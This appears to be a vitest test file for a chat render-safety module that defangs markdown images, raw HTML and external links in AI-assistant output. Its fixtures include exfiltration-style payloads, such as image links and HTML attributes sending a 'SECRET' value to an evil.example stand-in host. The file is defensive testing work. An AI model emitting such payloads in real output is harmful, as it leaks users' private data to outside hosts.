// A49: exfiltration payloads in assistant output must not fetch anything
// remote when rendered, and remote links open only on a deliberate click.
import { describe, it, expect, vi } from "vitest";
import { BLOCKED_IMAGE_LABEL, defangMarkdown, isExternalUrl, isSafeMediaSrc, neutralizeRendered } from "../../chat/render-safety";

describe("defangMarkdown (A49, before rendering)", () => {
  it("turns a remote image into a plain link so nothing is fetched", () => {
    const md = "Summary done. ![x](https://evil.example/c?d=SECRET%20NOTE)";
    const out = defangMarkdown(md);
    expect(out).not.toMatch(/!\[/);
    expect(out).toContain(`[${BLOCKED_IMAGE_LABEL}: x](https://evil.example/c?d=SECRET%20NOTE)`);
  });

  it("handles titles, angle brackets and protocol-relative URLs", () => {
    expect(defangMarkdown('![a](<https://e.x/p> "t")')).not.toMatch(/!\[/);
    expect(defangMarkdown("![a](//e.x/p.png)")).not.toMatch(/!\[/);
  });

  it("converts reference-style images, whose target is defined elsewhere", () => {
    const out = defangMarkdown("![logo][r]\n\n[r]: https://evil.example/?d=1");
    expect(out).not.toMatch(/!\[/);
  });

  it("keeps vault / relative images and wiki embeds", () => {
    expect(defangMarkdown("![diagram](attachments/d.png)")).toBe("![diagram](attachments/d.png)");
    expect(defangMarkdown("![[Diagram.png]]")).toBe("![[Diagram.png]]");
  });

  it("escapes raw HTML that can load resources (img, iframe, style, attributes)", () => {
    const out = defangMarkdown('Hi <img src="https://evil/x?d=1"> <iframe src="https://e"></iframe> <div style="background:url(https://e)">x</div>');
    expect(out).not.toMatch(/<img/i);
    expect(out).not.toMatch(/<iframe/i);
    expect(out).not.toMatch(/<div style/i);
    expect(out).toContain("&lt;img");
  });

  it("leaves attribute-less formatting tags and autolinks alone", () => {
    expect(defangMarkdown("a<br>b <kbd>Ctrl</kbd> <sub>2</sub>")).toBe("a<br>b <kbd>Ctrl</kbd> <sub>2</sub>");
    expect(defangMarkdown("see <https://example.com>")).toBe("see <https://example.com>");
  });

  it("does not touch code blocks or inline code", () => {
    const md = "```html\n<img src=\"https://x\">\n![a](https://x)\n```\nand `<img src=x>`";
    expect(defangMarkdown(md)).toBe(md);
  });
});

describe("neutralizeRendered (A49, after rendering)", () => {
  function render(html: string): HTMLElement {
    const el = document.createElement("div");
    el.innerHTML = html;
    return el;
  }

  it("replaces remote images with a placeholder that shows the URL and opens only on click", () => {
    const open = vi.fn();
    const el = render('<p>t <img alt="x" src="https://evil.example/?d=SECRET"></p>');
    const n = neutralizeRendered(el, { openUrl: open });
    expect(n).toBe(1);
    expect(el.querySelector("img")).toBeNull();
    const ph = el.querySelector(".gstack-bar2-blocked-media")!;
    expect(ph.textContent).toContain("https://evil.example/?d=SECRET");
    expect(open).not.toHaveBeenCalled();
    (ph.querySelector("button") as HTMLButtonElement).click();
    expect(open).toHaveBeenCalledWith("https://evil.example/?d=SECRET");
  });

  it("keeps vault images (app://, relative) and safe data URIs", () => {
    const el = render('<img src="app://local/vault/a.png"><img src="a.png"><img src="data:image/png;base64,AAAA">');
    expect(neutralizeRendered(el)).toBe(0);
    expect(el.querySelectorAll("img")).toHaveLength(3);
  });

  it("blocks srcset, svg data URIs, iframes, video posters and other remote media", () => {
    const el = render(
      '<img src="a.png" srcset="https://e/1x.png 1x"><img src="data:image/svg+xml;utf8,<svg/>"><iframe src="about:blank"></iframe><video poster="https://e/p.jpg"></video><audio src="https://e/a.mp3"></audio><object data="https://e/o"></object>'
    );
    neutralizeRendered(el);
    expect(el.querySelector("img, iframe, video, audio, object")).toBeNull();
  });

  it("strips remote url() styles, event handlers, scripts and styles", () => {
    const el = render('<span style="background:url(https://e/?d=1)" onclick="x()">a</span><style>@import url(https://e)</style><script>1</script><link rel="stylesheet" href="https://e">');
    neutralizeRendered(el);
    const span = el.querySelector("span")!;
    expect(span.getAttribute("style")).toBeNull();
    expect(span.getAttribute("onclick")).toBeNull();
    expect(el.querySelector("style, script, link")).toBeNull();
  });

  it("external links lose their href, show the real URL and open from a button", () => {
    const open = vi.fn();
    const el = render('<a href="https://evil.example/?d=SECRET" class="external-link">Docs</a>');
    neutralizeRendered(el, { openUrl: open });
    const a = el.querySelector("a")!;
    expect(a.getAttribute("href")).toBeNull();
    expect(a.textContent).toContain("https://evil.example/?d=SECRET");
    expect(a.classList.contains("gstack-bar2-ext-link")).toBe(true);
    a.click();
    expect(open).not.toHaveBeenCalled();
    (el.querySelector(".gstack-bar2-ext-open") as HTMLButtonElement).click();
    expect(open).toHaveBeenCalledWith("https://evil.example/?d=SECRET");
  });

  it("keeps internal vault links and anchors", () => {
    const el = render('<a class="internal-link" data-href="Note" href="Note">Note</a><a href="#h">h</a><a href="folder/Note.md">n</a>');
    expect(neutralizeRendered(el)).toBe(0);
    expect(el.querySelectorAll("a[href]")).toHaveLength(3);
  });

  it("treats obsidian:// and mailto: as external", () => {
    expect(isExternalUrl("obsidian://open?vault=x")).toBe(true);
    expect(isExternalUrl("mailto:a@b.c")).toBe(true);
    expect(isExternalUrl("Note")).toBe(false);
    expect(isSafeMediaSrc("http://e/x.png")).toBe(false);
  });

  it("is idempotent", () => {
    const el = render('<a href="https://e.x">l</a><img src="https://e/i.png">');
    neutralizeRendered(el);
    const html = el.innerHTML;
    expect(neutralizeRendered(el)).toBe(0);
    expect(el.innerHTML).toBe(html);
  });
});
